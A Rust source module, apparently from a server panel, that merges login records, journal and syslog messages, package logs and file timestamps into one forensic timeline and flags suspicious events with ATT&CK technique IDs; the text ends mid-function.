// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! What happened on this machine, on one time line: logins and refused ones, sudo, accounts, packages,
//! services, scheduled jobs, kernel events, clock changes, files created and changed in the places
//! that matter, programs still running, and the panel's own changes. Every source has its own format
//! and its own clock; an investigation needs them side by side (NIST SP 800-86, 4.2 and 6.3: the
//! sequence of events is reconstructed from several sources, each time stamp noted with its zone).
//!
//! | Source | Read from |
//! |---|---|
//! | logins, boots, clock changes | wtmp (utmp(5) records, the rotated file too), or wtmpdb where it replaced it |
//! | refused logins | btmp |
//! | sshd, sudo, su, account tools, cron, units, kernel | the journal; /var/log/auth.log or secure where there is none |
//! | packages | dpkg.log, dnf.rpm.log, pacman.log |
//! | files | statx(2) of /etc, the homes' dot files, temporary, local program and unit directories |
//! | running programs | /proc |
//!
//! It only reads. A time stamp proves nothing by itself: root can set a file's times (T1070.006) and
//! edit every log here (T1070.002), so what matters is where the sources disagree. The birth time and
//! the change time can't be set with touch(1).
//!
//! [`csv`] writes what Timesketch reads (message, datetime, timestamp_desc:
//! <https://timesketch.org/guides/user/import-from-json-csv/>), [`bodyfile`] what mactime(1) of The
//! Sleuth Kit reads.

use std::collections::{BTreeMap, HashMap};
use std::os::unix::fs::MetadataExt;

use serde::Serialize;

use crate::distro::Family;
use crate::fsys::Root;
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::util::{ellipsize, sanitize};

/// Where an event comes from, which is also what the page's tabs filter by.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Source {
    /// Somebody logged in, out, or was refused.
    Login,
    /// sudo, su, doas, polkit: somebody did something as another account.
    Privilege,
    /// An account, a group or a password changed.
    Account,
    /// A package was installed, upgraded or removed.
    Package,
    /// A file was created, or its content or its metadata changed.
    File,
    /// A unit started, stopped or failed.
    Service,
    /// A scheduled job ran.
    Job,
    /// Somebody typed a command (from a shell history that notes the time).
    Command,
    /// A program that still runs was started.
    Program,
    /// The machine started or stopped, or its clock was set.
    Machine,
    /// The kernel: crashes, modules, promiscuous mode, new USB devices, out of memory.
    Kernel,
    /// A change made with the panel.
    Panel,
}

impl Source {
    /// The word in the list and on the command line.
    pub fn label(self) -> &'static str {
        match self {
            Source::Login => "login",
            Source::Privilege => "privilege",
            Source::Account => "account",
            Source::Package => "package",
            Source::File => "file",
            Source::Service => "service",
            Source::Job => "job",
            Source::Command => "command",
            Source::Program => "program",
            Source::Machine => "machine",
            Source::Kernel => "kernel",
            Source::Panel => "panel",
        }
    }
}

/// One event.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Event {
    /// Seconds since 1970, UTC.
    pub at: i64,
    /// Where it comes from.
    pub source: Source,
    /// How much it matters by itself.
    pub level: Level,
    /// The account, where the source names one.
    pub who: String,
    /// What happened, in words.
    pub what: String,
    /// Where it is written: the file, or the journal.
    pub from: String,
    /// Why it deserves a look, with the ATT&CK technique; empty for ordinary events.
    pub why: String,
    /// How often it happened, where repeated events were folded into the first.
    pub times: usize,
}

impl Event {
    /// An ordinary event.
    pub fn new(at: i64, source: Source, who: impl AsRef<str>, what: impl AsRef<str>, from: &str) -> Event {
        Event { at, source, level: Level::Info, who: sanitize(who.as_ref()), what: sanitize(what.as_ref()), from: from.to_string(), why: String::new(), times: 1 }
    }

    /// One that deserves a look, and why.
    pub fn flag(mut self, level: Level, why: &str) -> Event {
        self.level = level;
        self.why = why.to_string();
        self
    }
}

/// The time line, and what went into it.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Timeline {
    /// From when, seconds since 1970.
    pub from: i64,
    /// Until when.
    pub to: i64,
    /// The events, oldest first.
    pub events: Vec<Event>,
    /// Each source: how many events it gave, or why it couldn't be read.
    pub read: Vec<(String, Result<usize, String>)>,
    /// The most events shown were reached: the oldest are left out.
    pub cut: bool,
}

/// At most this many events are kept; the newest.
const MAX_EVENTS: usize = 20_000;
/// At most this many files are looked at.
const MAX_FILES: usize = 400_000;

// ------------------------------------------------------------------------------- times

/// A local date and time as seconds since 1970; None for one that doesn't exist.
pub fn local(y: i32, mo: i32, d: i32, h: i32, mi: i32, s: i32) -> Option<i64> {
    if !(1970..=2200).contains(&y) || !(1..=12).contains(&mo) || !(1..=31).contains(&d) || !(0..=24).contains(&h) || !(0..=59).contains(&mi) || !(0..=60).contains(&s) {
        return None;
    }
    // SAFETY: a zeroed tm is a valid argument; mktime reads and normalizes it.
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    (tm.tm_year, tm.tm_mon, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec, tm.tm_isdst) = (y - 1900, mo - 1, d, h, mi, s, -1);
    // SAFETY: tm is initialized.
    let t = unsafe { libc::mktime(&mut tm) };
    // the 31st of a month with 30 days comes back as the 1st of the next
    (t != -1 && tm.tm_mday == d || h == 24).then_some(t as i64)
}

/// The numbers in a date or time ("2026-12-24T10:00:05"), as many as there are.
fn numbers(s: &str) -> Vec<i32> {
    s.split(|c: char| !c.is_ascii_digit()).filter(|p| !p.is_empty()).map_while(|p| p.parse().ok()).collect()
}

/// A moment a person or a log writes: "now", "90m" "2h" "3d" "1w" (that long before `now`),
/// "2026-12-24", "2026-12-24 10:00", with seconds, and with Z or +01:00 for another zone than this
/// machine's. None for anything else.
pub fn moment(s: &str, now: i64) -> Option<i64> {
    let s = s.trim();
    if s == "now" {
        return Some(now);
    }
    if let Some(n) = s.strip_suffix(['m', 'h', 'd', 'w'])
        && let Ok(n) = n.trim().parse::<i64>()
    {
        let unit = match s.as_bytes()[s.len() - 1] { b'm' => 60, b'h' => 3600, b'd' => 86_400, _ => 604_800 };
        return n.checked_mul(unit).filter(|n| *n >= 0).map(|n| (now - n).max(0));
    }
    let (date, rest) = s.split_at_checked(10)?;
    let b = date.as_bytes();
    if !(b[4] == b'-' && b[7] == b'-') {
        return None;
    }
    let d = numbers(date);
    let rest = rest.trim_start_matches(['T', ' ']);
    // the zone: Z, +01:00, +0100
    let (time, zone) = match rest.find(['Z', '+', '-']) {
        Some(i) => (&rest[..i], Some(&rest[i..])),
        None => (rest, None),
    };
    let t = numbers(time.split(['.', ',']).next().unwrap_or(""));
    let [y, mo, day] = d[..] else { return None };
    if !time.trim().is_empty() && t.len() < 2 || t.len() > 3 {
        return None;
    }
    let (h, mi, se) = (t.first().copied().unwrap_or(0), t.get(1).copied().unwrap_or(0), t.get(2).copied().unwrap_or(0));
    let Some(z) = zone else { return local(y, mo, day, h, mi, se) };
    if !(1..=12).contains(&mo) || !(1..=31).contains(&day) || h > 24 || mi > 59 || se > 60 {
        return None;
    }
    let utc = crate::util::epoch_of(y.into(), mo.into(), day.into(), h.into(), mi.into(), se.into())? as i64;
    let digits: String = z.chars().filter(char::is_ascii_digit).collect();
    let off = match digits.len() {
        0 if z.starts_with('Z') => 0,
        2 => digits.parse::<i64>().ok()? * 3600,
        4 => digits[..2].parse::<i64>().ok()? * 3600 + digits[2..].parse::<i64>().ok()? * 60,
        _ => return None,
    };
    Some(if z.starts_with('-') { utc + off } else { utc - off })
}

/// "Dec 24 10:00:05", the traditional syslog stamp, which has no year: the last such day before `now`.
fn syslog_moment(s: &str, now: i64) -> Option<i64> {
    const M: [&str; 12] = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
    let mut w = s.split_whitespace();
    let name = w.next()?;
    let mo = M.iter().position(|m| *m == name)? as i32 + 1;
    let d: i32 = w.next()?.parse().ok()?;
    let t = numbers(w.next()?);
    let [h, mi, se] = t[..] else { return None };
    let year = crate::util::civil(now.max(0) as u64).0 as i32;
    [year, year - 1].into_iter().filter_map(|y| local(y, mo, d, h, mi, se)).find(|t| *t <= now + 86_400)
}

/// A moment as local "2026-12-24 10:00:05".
pub fn stamp(at: i64) -> String {
    crate::util::fmt_stamp(at).get(..19).unwrap_or("").to_string()
}

// ------------------------------------------------------------------------------- login records

/// The size of a utmp record on the 64-bit systems the panel runs on: ut_type at 0, ut_line[32] at 8,
/// ut_user[32] at 44, ut_host[256] at 76, ut_tv at 340 (utmp(5)).
const REC: usize = 384;

/// The records of a wtmp or btmp file, oldest first: (type, line, user, host, time).
fn records(bytes: &[u8]) -> Vec<(i16, String, String, String, i64)> {
    let text = |b: &[u8]| String::from_utf8_lossy(&b[..b.iter().position(|c| *c == 0).unwrap_or(b.len())]).into_owned();
    bytes.as_chunks::<REC>().0.iter().map(|r| (i16::from_ne_bytes([r[0], r[1]]), text(&r[8..40]), text(&r[44..76]), text(&r[76..332]), i64::from(u32::from_ne_bytes([r[340], r[341], r[342], r[343]])))).collect()
}

/// wtmp as events: logins, logouts (the end of a session says on which terminal), boots, shutdowns and
/// clock changes. A record whose time is zero in the middle of the file is one somebody blanked.
pub fn wtmp_events(bytes: &[u8], file: &str) -> Vec<Event> {
    let mut out = Vec::new();
    // who is on which terminal, for the record that ends the session (it has no name)
    let mut on: HashMap<String, String> = HashMap::new();
    let mut last = 0;
    let mut clock: Option<i64> = None;
    for (kind, line, user, host, at) in records(bytes) {
        if at == 0 && kind == 0 && last > 0 {
            out.push(Event::new(last, Source::Login, "", "a login record was blanked after this one", file).flag(Level::Alert, "records are only appended here: zeroes in the middle are the trace of a log cleaner (T1070.002)"));
            continue;
        }
        if at == 0 {
            continue;
        }
        // records are appended as things happen: a jump back is a clock set back, or an edited file
        if last > at + 3600 && clock.is_none() {
            out.push(Event::new(at, Source::Login, "", format!("the login records jump back from {}", stamp(last)), file).flag(Level::Review, "the clock was set back, or records were inserted (T1070.006)"));
        }
        last = at;
        match kind {
            2 => out.push(Event::new(at, Source::Machine, "", format!("the machine started (kernel {})", if host.is_empty() { "unknown" } else { &host }), file)),
            1 if user == "shutdown" => out.push(Event::new(at, Source::Machine, "", "the machine was shut down", file)),
            4 => clock = Some(at),
            3 => {
                if let Some(old) = clock.take() {
                    let by = at - old;
                    let e = Event::new(at, Source::Machine, "", format!("the clock was set {} by {}", if by < 0 { "back" } else { "forward" }, crate::util::fmt_duration(by.unsigned_abs())), file);
                    out.push(if by.abs() > 300 { e.flag(Level::Review, "every time stamp around it is off by that much (T1070.006)") } else { e });
                }
            }
            7 => {
                on.insert(line.clone(), user.clone());
                let from = if host.is_empty() || host.starts_with(':') { "here".to_string() } else { format!("from {host}") };
                let e = Event::new(at, Source::Login, &user, format!("logged in {from} on {line}"), file);
                out.push(if user == "root" && from != "here" { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e });
            }
            8 => {
                if let Some(u) = on.remove(&line) {
                    out.push(Event::new(at, Source::Login, u, format!("logged out of {line}"), file));
                }
            }
            _ => {}
        }
    }
    out
}

/// btmp as events: one per source and name tried, with how often and until when. On a machine that faces
/// the internet they are thousands.
pub fn btmp_events(bytes: &[u8], file: &str, from: i64, to: i64, known: &[String]) -> Vec<Event> {
    let mut by: BTreeMap<(String, String), (i64, i64, usize)> = BTreeMap::new();
    for (_, line, user, host, at) in records(bytes) {
        if at < from || at > to {
            continue;
        }
        let e = by.entry((if host.is_empty() { line } else { host }, user)).or_insert((at, at, 0));
        *e = (e.0.min(at), e.1.max(at), e.2 + 1);
    }
    by.into_iter()
        .map(|((host, user), (first, last, n))| {
            let mut e = Event::new(first, Source::Login, &user, format!("refused, from {host}{}", if n > 1 { format!(": {n} times until {}", stamp(last)) } else { String::new() }), file);
            e.times = n;
            if n >= 5 && known.contains(&user) { e.flag(Level::Review, "somebody tries a name that exists here (T1110.001)") } else { e }
        })
        .collect()
}

// ------------------------------------------------------------------------------- the journal

/// `e` with what the command `c` in it shows, the plainest sign of several.
fn judged(e: Event, c: &str) -> Event {
    match crate::security::script::judge(c, false).iter().max_by_key(|s| s.sure) {
        Some(s) => e.flag(if s.sure { Level::Alert } else { Level::Review }, s.what),
        None => e,
    }
}

/// What one log message is, by the program that wrote it; None for the ones that say nothing about who
/// did what.
pub fn message(at: i64, program: &str, msg: &str, from: &str) -> Option<Event> {
    let msg = msg.trim();
    let after = |p: &str| msg.split_once(p).map(|(_, r)| r);
    let word = |s: &str| s.split([' ', ',', ':']).next().unwrap_or("").trim_matches(['\'', '"']).to_string();
    let field = |k: &str| after(k).map(word).unwrap_or_default();
    let ev = |s, who: &str, what: String| Some(Event::new(at, s, who, what, from));
    match program {
        p if p.starts_with("sshd") => {
            if let Some(r) = msg.strip_prefix("Accepted ") {
                let how = word(r);
                let (who, host) = (field(" for "), field(" from "));
                let key = r.split_once(": ").map(|(_, k)| format!(", key {k}")).unwrap_or_default();
                let e = Event::new(at, Source::Login, &who, format!("SSH login with {how} from {host}{key}"), from);
                return Some(if who == "root" { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e });
            }
            if let Some(rest) = msg.strip_prefix("Failed ") {
                let who = after("invalid user ").map(word).unwrap_or_else(|| field(" for "));
                return ev(Source::Login, &who, format!("SSH login refused ({}) from {}{}", word(rest), field(" from "), if msg.contains("invalid user") { ", no such account" } else { "" }));
            }
            if msg.contains("maximum authentication attempts exceeded") {
                return ev(Source::Login, &field(" for "), format!("SSH: too many attempts from {}", field(" from ")));
            }
            None
        }
        "sudo" | "doas" | "sudo-rs" => {
            let who = word(msg.trim_start_matches("pam_unix(sudo:auth): ").trim_start());
            if let Some(c) = after("COMMAND=") {
                let user = field("USER=");
                let e = Event::new(at, Source::Privilege, &who, format!("sudo as {user}: {}", crate::report::process::line_without_secrets(c)), from);
                if msg.contains("NOT in sudoers") || msg.contains("command not allowed") {
                    return Some(e.flag(Level::Review, "refused: the account may not do that (T1548.003)"));
                }
                return Some(judged(e, c));
            }
            if msg.contains("authentication failure") {
                return ev(Source::Privilege, &field("ruser="), "sudo: wrong password".into());
            }
            None
        }
        "su" | "su-l" | "runuser" => {
            let to = after("(to ").map(|r| r.split(')').next().unwrap_or("").to_string())?;
            let who = msg.split_once(") ").map(|(_, r)| word(r)).unwrap_or_default();
            if msg.contains("FAILED") {
                return Some(Event::new(at, Source::Privilege, &who, format!("su to {to} refused"), from).flag(Level::Review, "a wrong password for another account (T1548)"));
            }
            ev(Source::Privilege, &who, format!("su to {to}"))
        }
        "pkexec" | "polkitd" if msg.contains("COMMAND=") || msg.contains("Executing command") => ev(Source::Privilege, &word(msg), format!("polkit: {}", ellipsize(msg, 200))),
        "useradd" | "adduser" => {
            if msg.starts_with("new user: ") {
                let (n, uid) = (after("name=").map(word).unwrap_or_default(), field("UID="));
                let e = Event::new(at, Source::Account, &n, format!("account made (UID {uid}, shell {})", after("shell=").map(word).unwrap_or_default()), from);
                return Some(if uid == "0" { e.flag(Level::Alert, "a second account with UID 0 is root under another name (T1136.001)") } else { e.flag(Level::Review, "a new account: expected? (T1136.001)") });
            }
            None
        }
        "usermod" | "gpasswd" | "groupmems" => {
            let what = ellipsize(msg, 160);
            let grown = msg.contains("add '") || msg.contains("added by");
            let e = Event::new(at, Source::Account, after("add '").map(word).unwrap_or_default(), &what, from);
            let strong = ["sudo", "wheel", "docker", "lxd", "disk", "root", "adm", "shadow"].iter().any(|g| msg.contains(&format!("'{g}'")) || msg.contains(&format!("group {g}")));
            Some(if grown && strong { e.flag(Level::Review, "that group leads to root (T1098.007)") } else { e })
        }
        "userdel" | "groupadd" | "groupdel" | "groupmod" | "chage" | "chfn" | "chsh" => ev(Source::Account, &after("name=").or_else(|| after("user '")).map(word).unwrap_or_default(), ellipsize(msg, 160)),
        "passwd" | "chpasswd" | "unix_chkpwd" if msg.contains("password changed for") => ev(Source::Account, &field("password changed for "), "password changed".into()),
        p if matches!(p.to_ascii_lowercase().as_str(), "cron" | "crond" | "anacron" | "atd") => {
            let who = msg.strip_prefix('(').and_then(|r| r.split(')').next()).unwrap_or("").to_string();
            let c = after(" CMD (").map(|c| c.trim_end_matches(')')).or_else(|| after("Job `").and_then(|r| r.split('\'').next()))?;
            let e = Event::new(at, Source::Job, &who, format!("ran: {}", crate::report::process::line_without_secrets(c)), from);
            Some(judged(e, c))
        }
        "kernel" => {
            let s = |l, why: &str| Some(Event::new(at, Source::Kernel, "", ellipsize(msg, 200), from).flag(l, why));
            if msg.contains("module verification failed") || msg.contains("loading out-of-tree module") {
                return s(Level::Review, "a module that isn't the kernel's own was loaded (T1547.006)");
            }
            // what bridges and containers do all day: their own ends of virtual cables
            let cable = msg.trim_start_matches("device ").split([' ', ':']).next().is_some_and(|i| ["veth", "tap", "vnet", "cali", "lxc", "cni", "fwpr", "fwln"].iter().any(|p| i.starts_with(p)));
            if msg.contains("entered promiscuous mode") && !cable {
                return s(Level::Review, "an interface reads everybody's traffic: a capture, a bridge or a container (T1040)");
            }
            if msg.contains(" segfault at ") || msg.contains("general protection fault") {
                return s(Level::Review, "a program crashed: a bug, or an attempt to exploit it (T1211)");
            }
            if msg.contains("Out of memory: Killed process") || msg.contains("oom-kill:") && !msg.contains("constraint") {
                return s(Level::Review, "memory ran out, and the kernel ended a program");
            }
            if msg.contains("New USB device found") || msg.contains("Direct-Access") {
                return s(Level::Info, "");
            }
            if msg.contains("audit: backlog limit exceeded") || msg.contains("audit_lost") {
                return s(Level::Review, "the audit log lost events here (T1685.004)");
            }
            if msg.contains("I/O error") || msg.contains("EXT4-fs error") || msg.contains("Corruption of in-memory data") {
                return s(Level::Review, "a disk or a file system reports damage");
            }
            None
        }
        _ => None,
    }
}

/// The programs whose messages say who did what.
const PROGRAMS: &[&str] = &[
    "sshd", "sshd-session", "sshd-auth", "sudo", "sudo-rs", "doas", "su", "su-l", "pkexec", "polkitd", "useradd", "adduser", "usermod", "userdel", "groupadd", "groupdel", "groupmod", "gpasswd", "groupmems", "passwd", "chpasswd", "chage", "chsh", "chfn", "CRON", "cron", "crond",
    "anacron", "atd",
];
/// systemd's own messages by their IDs (sd-messages.h): what each says.
const UNITS: &[(&str, &str, Level)] = &[
    ("39f53479d3a045ac8e11786248231fbf", "started", Level::Info),
    ("9d1aaa27d60140bd96365438aad20286", "stopped", Level::Info),
    ("be02cf6855d2428ba40df7e9d022f03d", "couldn't be started", Level::Review),
    ("d9b373ed55a64feb8242e02dbe79a49c", "failed", Level::Review),
    ("fe6faa94e7774663a0da52717891d8ef", "ran out of memory", Level::Review),
    ("fc2e22bc6ee647b6b90729ab34a250b1", "crashed", Level::Review),
    ("c7a787079b354eaaa9e77b371893cd27", "the clock was set", Level::Review),
    ("45f82f4aef7a4bbf942ce861d1f20990", "the time zone was changed", Level::Info),
];

/// One line of `journalctl -o json` as an event.
pub fn journal_event(line: &str) -> Option<Event> {
    let v: serde_json::Value = serde_json::from_str(line).ok()?;
    // a field with bytes that aren't text comes as an array of numbers
    let get = |k: &str| match v.get(k) {
        Some(serde_json::Value::String(s)) => s.clone(),
        Some(serde_json::Value::Array(a)) => String::from_utf8_lossy(&a.iter().filter_map(|n| n.as_u64().map(|n| n as u8)).collect::<Vec<u8>>()).into_owned(),
        _ => String::new(),
    };
    let at = get("__REALTIME_TIMESTAMP").parse::<i64>().ok()? / 1_000_000;
    let id = get("MESSAGE_ID");
    if let Some((_, what, level)) = UNITS.iter().find(|(i, ..)| *i == id) {
        let unit = [get("UNIT"), get("COREDUMP_EXE"), get("USER_UNIT")].into_iter().find(|u| !u.is_empty()).unwrap_or_default();
        return Some(if what.starts_with("the ") {
            Event::new(at, Source::Machine, "", what, "journal").flag(*level, if *level == Level::Review { "every time stamp around it may be off (T1070.006)" } else { "" })
        } else if unit.is_empty() {
            return None;
        } else {
            Event::new(at, Source::Service, "", format!("{unit} {what}"), "journal").flag(*level, "")
        });
    }
    let program = [get("SYSLOG_IDENTIFIER"), get("_COMM")].into_iter().find(|p| !p.is_empty())?;
    message(at, &program, &get("MESSAGE"), "journal")
}

/// The journal's part of the window.
fn journal(ctx: &Ctx, from: i64, to: i64) -> Result<Vec<Event>, String> {
    if !ctx.have("journalctl") {
        return Err("journalctl isn't here".into());
    }
    let (since, until) = (format!("--since=@{from}"), format!("--until=@{to}"));
    let ids: Vec<String> = UNITS.iter().map(|(i, ..)| format!("MESSAGE_ID={i}")).collect();
    let who: Vec<String> = PROGRAMS.iter().map(|p| format!("SYSLOG_IDENTIFIER={p}")).collect();
    let mut argv = vec!["journalctl", "-q", "--no-pager", "-o", "json", "-n", "200000", &since, &until, "--output-fields=MESSAGE,MESSAGE_ID,SYSLOG_IDENTIFIER,_COMM,UNIT,USER_UNIT,COREDUMP_EXE"];
    argv.extend(who.iter().map(String::as_str));
    argv.push("+");
    argv.extend(ids.iter().map(String::as_str));
    argv.extend(["+", "_TRANSPORT=kernel"]);
    let o = ctx.cmd_metadata(&argv);
    if !o.ok() && o.out.is_empty() {
        return Err(o.reason());
    }
    Ok(o.out.lines().filter_map(journal_event).collect())
}

/// /var/log/auth.log or secure as events, where there is no journal: the ISO stamps rsyslog writes by
/// default now, or the traditional ones.
pub fn syslog_events(text: &str, file: &str, now: i64) -> Vec<Event> {
    text.lines()
        .filter_map(|l| {
            let iso = l.as_bytes().first().is_some_and(u8::is_ascii_digit);
            let (at, rest) = if iso { l.split_once(' ').and_then(|(t, r)| Some((moment(t, now)?, r)))? } else { (syslog_moment(l.get(..15)?, now)?, l.get(16..)?) };
            // host program[pid]: message
            let (_, rest) = rest.split_once(' ')?;
            let (tag, msg) = rest.split_once(": ")?;
            message(at, tag.split('[').next().unwrap_or(tag), msg, file)
        })
        .collect()
}

// ------------------------------------------------------------------------------- packages

/// The package manager's log as events, the changes of one minute and one kind as one: an update of two
/// hundred packages is one thing that happened.
pub fn package_events(family: Family, text: &str, file: &str, now: i64) -> Vec<Event> {
    let mut by: BTreeMap<(i64, String), Vec<String>> = BTreeMap::new();
    for l in text.lines() {
        // the stamp: "2026-12-06 10:00:01 …" (dpkg), "2026-12-06T10:00:01+0000 …" (dnf), "[…] …" (pacman)
        let (t, parsed) = match family {
            Family::Debian => (l.get(..19).unwrap_or(""), crate::sys::packages::parse_dpkg_log(l)),
            Family::Rhel => (l.split(' ').next().unwrap_or(""), crate::sys::packages::parse_dnf_log(l)),
            Family::Arch => (l.trim_start_matches('[').split(']').next().unwrap_or(""), crate::sys::packages::parse_pacman_log(l)),
            Family::Other => return Vec::new(),
        };
        let (Some(at), Some(c)) = (moment(t, now), parsed.into_iter().next()) else { continue };
        let act = match c.action.as_str() {
            "install" | "installed" => "installed",
            "upgrade" | "upgraded" => "upgraded",
            "remove" | "purge" | "erase" | "erased" | "removed" => "removed",
            a => a,
        };
        let v = by.entry((at - at.rem_euclid(60), act.to_string())).or_default();
        let name = format!("{} {}", c.name, c.version);
        if !v.contains(&name) {
            v.push(name);
        }
    }
    by.into_iter()
        .map(|((at, act), names)| {
            let n = names.len();
            let mut e = Event::new(at, Source::Package, "", if n == 1 { format!("{act} {}", names[0]) } else { format!("{act} {n} packages: {}", ellipsize(&names.join(", "), 300)) }, file);
            e.times = n;
            e
        })
        .collect()
}

// ------------------------------------------------------------------------------- files

/// A file's facts, for its events and for the body file.
#[derive(Clone, Debug, PartialEq)]
pub struct Stat {
    pub path: String,
    pub inode: u64,
    /// The whole st_mode, with the file's type.
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
    pub size: u64,
    pub atime: i64,
    pub mtime: i64,
    pub ctime: i64,
    /// The birth time, where the file system keeps one (0: it doesn't).
    pub btime: i64,
}

/// The places whose files are looked at: (directory, how deep). Not everything on the disk: where
/// programs, start-up entries, settings, keys and temporary files are, which is where an intruder works
/// too. The homes are added with their dot files.
const PLACES: &[(&str, usize)] = &[
    ("/etc", 8), ("/root", 3), ("/tmp", 6), ("/var/tmp", 6), ("/dev/shm", 6), ("/usr/local", 8), ("/opt", 5), ("/usr/bin", 1), ("/usr/sbin", 1), ("/bin", 1), ("/sbin", 1), ("/boot", 3), ("/var/spool/cron", 3), ("/var/spool/at", 2),
    ("/usr/lib/systemd/system", 2), ("/usr/lib/modules-load.d", 1), ("/usr/lib/security", 1), ("/usr/lib64/security", 1), ("/usr/lib/x86_64-linux-gnu/security", 1), ("/var/www", 6), ("/srv", 5), ("/run/systemd/system", 2),
];

/// Every file of [`PLACES`] and of the homes, once; and whether there were more than [`MAX_FILES`].
pub fn walk(root: &Root) -> (Vec<Stat>, bool) {
    let mut out = Vec::new();
    let mut todo: Vec<(String, usize)> = PLACES.iter().map(|(p, d)| (p.to_string(), *d)).collect();
    // two levels of a home, and everything below its hidden directories that start or let somebody in
    for h in crate::sys::preload::homes(root) {
        if !PLACES.iter().any(|(p, _)| *p == h) {
            todo.push((h.clone(), 2));
        }
        todo.extend([".ssh", ".config/systemd", ".config/autostart", ".local/bin", ".local/share/systemd"].iter().map(|d| (format!("{h}/{d}"), 4)));
    }
    let mut seen = std::collections::HashSet::new();
    let mut cut = false;
    while let Some((dir, depth)) = todo.pop() {
        // /bin is a link to /usr/bin on most systems, and a directory of two places is read once
        let Ok(m) = std::fs::symlink_metadata(root.p(&dir)) else { continue };
        if !m.is_dir() || !seen.insert((m.dev(), m.ino())) {
            continue;
        }
        let Ok(rd) = std::fs::read_dir(root.p(&dir)) else { continue };
        for e in rd.flatten() {
            if out.len() >= MAX_FILES {
                cut = true;
                return (out, cut);
            }
            let Ok(m) = e.metadata() else { continue };
            let path = format!("{}/{}", dir.trim_end_matches('/'), e.file_name().to_string_lossy());
            if m.is_dir() && depth > 1 {
                todo.push((path.clone(), depth - 1));
            }
            out.push(stat_of(path, &m));
        }
    }
    (out, cut)
}

/// The facts of one file.
pub fn stat_of(path: String, m: &std::fs::Metadata) -> Stat {
    let btime = m.created().ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs() as i64);
    Stat { path, inode: m.ino(), mode: m.mode(), uid: m.uid(), gid: m.gid(), size: m.len(), atime: m.atime(), mtime: m.mtime(), ctime: m.ctime(), btime }
}

/// Why a change to this path deserves a look; None for ordinary ones.
fn place_note(p: &str, mode: u32) -> Option<(Level, &'static str)> {
    let exec = mode & 0o111 != 0 && mode & libc::S_IFMT == libc::S_IFREG;
    let name = p.rsplit('/').next().unwrap_or("");
    if exec && ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| p.starts_with(d)) {
        return Some((Level::Review, "a program in a temporary directory (T1059, T1105)"));
    }
    if p == "/etc/ld.so.preload" {
        return Some((Level::Alert, "a library loaded into every program (T1574.006)"));
    }
    if name == "authorized_keys" || name == "authorized_keys2" {
        return Some((Level::Review, "who may log in with a key (T1098.004)"));
    }
    if p.starts_with("/etc/cron") || p.starts_with("/var/spool/cron") || p.starts_with("/var/spool/at") {
        return Some((Level::Review, "scheduled work (T1053.003)"));
    }
    if p.contains("/systemd/") && [".service", ".timer", ".socket", ".path", ".conf"].iter().any(|e| name.ends_with(e)) {
        return Some((Level::Review, "what systemd starts (T1543.002)"));
    }
    if p.starts_with("/etc/sudoers") || p.starts_with("/etc/pam.d/") || p.contains("/security/pam_") {
        return Some((Level::Review, "who may become root, and how logins are checked (T1548.003, T1556.003)"));
    }
    if matches!(p, "/etc/passwd" | "/etc/shadow" | "/etc/group") {
        return Some((Level::Review, "the accounts (T1136.001)"));
    }
    if p.starts_with("/etc/profile") || p.starts_with("/etc/bash") || matches!(name, ".bashrc" | ".profile" | ".bash_profile" | ".zshrc" | ".bash_logout") {
        return Some((Level::Review, "runs at every login (T1546.004)"));
    }
    if p.starts_with("/etc/ssh/") || p.starts_with("/etc/modprobe.d/") || p.starts_with("/etc/modules") || p.starts_with("/etc/udev/rules.d/") {
        return Some((Level::Review, "settings an intruder changes to stay"));
    }
    if mode & 0o6000 != 0 && exec {
        return Some((Level::Review, "runs with its owner's or group's rights, whoever starts it (T1548.001)"));
    }
    None
}

/// The files' events in the window: created or replaced, content changed, metadata changed, those of one second as
/// one. Many files of one directory in one minute are one event: an update, an unpacked archive.
pub fn file_events(files: &[Stat], from: i64, to: i64) -> Vec<Event> {
    let in_window = |t: i64| t >= from && t <= to && t > 0;
    let names = crate::sys::proc::user_names();
    // (minute, directory, what) -> the files
    let mut by: BTreeMap<(i64, String, &'static str), Vec<(&Stat, i64)>> = BTreeMap::new();
    for f in files {
        // the private directories systemd makes for a service (PrivateTmp=), not what is in them
        if f.mode & libc::S_IFMT == libc::S_IFDIR && (f.path.starts_with("/tmp/systemd-private-") || f.path.starts_with("/var/tmp/systemd-private-")) && f.path.trim_start_matches("/var").split('/').count() <= 4 {
            continue;
        }
        let dir = f.path.rsplit_once('/').map_or("/", |(d, _)| if d.is_empty() { "/" } else { d }).to_string();
        let mut add = |t: i64, what| by.entry((t - t.rem_euclid(60), dir.clone(), what)).or_default().push((f, t));
        if in_window(f.btime) {
            // many programs save by writing a new file over the old one, which then is born anew
            add(f.btime, "created or replaced");
        }
        // a new file's content and metadata change as it is made
        if in_window(f.mtime) && (f.mtime - f.btime).abs() > 1 {
            add(f.mtime, "content changed");
        }
        if in_window(f.ctime) && (f.ctime - f.btime).abs() > 1 && (f.ctime - f.mtime).abs() > 1 {
            add(f.ctime, "mode, owner, name or times changed");
        }
    }
    let mut out = Vec::new();
    for ((minute, dir, what), v) in by {
        let (noted, plain): (Vec<_>, Vec<_>) = v.into_iter().partition(|(f, _)| place_note(&f.path, f.mode).is_some());
        let one = |(f, t): &(&Stat, i64)| {
            let e = Event::new(*t, Source::File, names.get(&f.uid).cloned().unwrap_or_else(|| f.uid.to_string()), format!("{} {what}", f.path), "file times");
            match place_note(&f.path, f.mode) {
                Some((l, why)) => e.flag(l, why),
                None => e,
            }
        };
        for part in [noted, plain] {
            if part.len() > 12 {
                let names: Vec<&str> = part.iter().map(|(f, _)| f.path.rsplit('/').next().unwrap_or("")).collect();
